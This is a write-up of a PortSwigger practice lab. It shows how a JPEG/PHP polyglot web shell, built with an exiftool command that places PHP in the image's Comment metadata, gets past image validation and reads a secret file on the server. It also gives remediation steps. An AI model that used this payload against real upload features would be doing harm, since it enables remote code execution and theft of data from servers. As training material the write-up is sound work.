# Remote code execution via polyglot web shell upload

**Category:** File upload
**Level:** Practitioner
**Mechanism:** Image/PHP polyglot → PHP execution → sensitive file disclosure

**Lab URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload

---

## Vulnerability

The avatar upload checks whether the file is a genuine image, but it does not prevent PHP code in the image metadata from executing. A polyglot JPEG/PHP file passes image validation, is stored with a `.php` extension in a web-accessible directory, and is interpreted by the server when requested. This allows an attacker to execute PHP in the context of the web process.

## Reconnaissance & Exploitation

Uploading a regular PHP file as the avatar was rejected with **“file is not a valid image”**. The application was checking that uploads contained valid image data, so a plain PHP web shell did not pass the validation.

To preserve a valid JPEG while adding executable PHP, I used ExifTool to place the payload in the image's `Comment` metadata and save the result as `polyglot.php`. The payload reads `/home/carlos/secret` and surrounds its output with markers:

```powershell
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" "%USERPROFILE%\Downloads\fotolab.jpg" -o polyglot.php
```

Uploading `polyglot.php` as the avatar succeeded. The application confirmed that the file was stored at `avatars/polyglot.php`:

```http
HTTP/2 200 OK

The file avatars/polyglot.php has been uploaded.
```

I then requested the uploaded file directly. Burp Proxy showed `GET /files/avatars/polyglot.php` returning `200 OK`. Although the response contained binary JPEG data, the PHP in the metadata executed and inserted the secret between the markers:

```http
GET /files/avatars/polyglot.php HTTP/2
Host: 0a0700b304fd14ba801f12d8007300ae.web-security-academy.net
Cookie: session=<authenticated session>
```

```http
HTTP/2 200 OK
Content-Length: 20386

...JPEG data and metadata...
START GxymDMfY5dDJCI5YvDHmfRk3A2N9TpLr END
...remaining JPEG data...
```

Submitting the extracted secret through the lab banner displayed **“Congratulations, you solved the lab!”**

## Impact

An attacker can execute PHP code by uploading a valid image containing a PHP payload and requesting it from the upload directory. The demonstrated payload disclosed a sensitive file readable by the web process. Other PHP operations could expose additional application data or enable further server-side actions.

## Remediation

- Decode and re-encode uploaded images with a trusted image-processing library, discarding their original metadata.
- Store uploads outside the web root, or configure the upload directory so the server does not execute scripts.
- Validate file content and extensions with a strict allowlist, and assign server-generated filenames.
- Run the application with least privilege so the web process cannot read files it does not need.

## References

- **OWASP:** A05:2021 Security Misconfiguration
- **CWE:** CWE-434 (Unrestricted Upload of File with Dangerous Type)

## Notes

- A plain PHP file was rejected, while the polyglot passed validation because it remained a valid JPEG.
- The `START` and `END` markers made the PHP output easy to locate inside the binary image response.
- The lab was confirmed solved after submitting the extracted secret.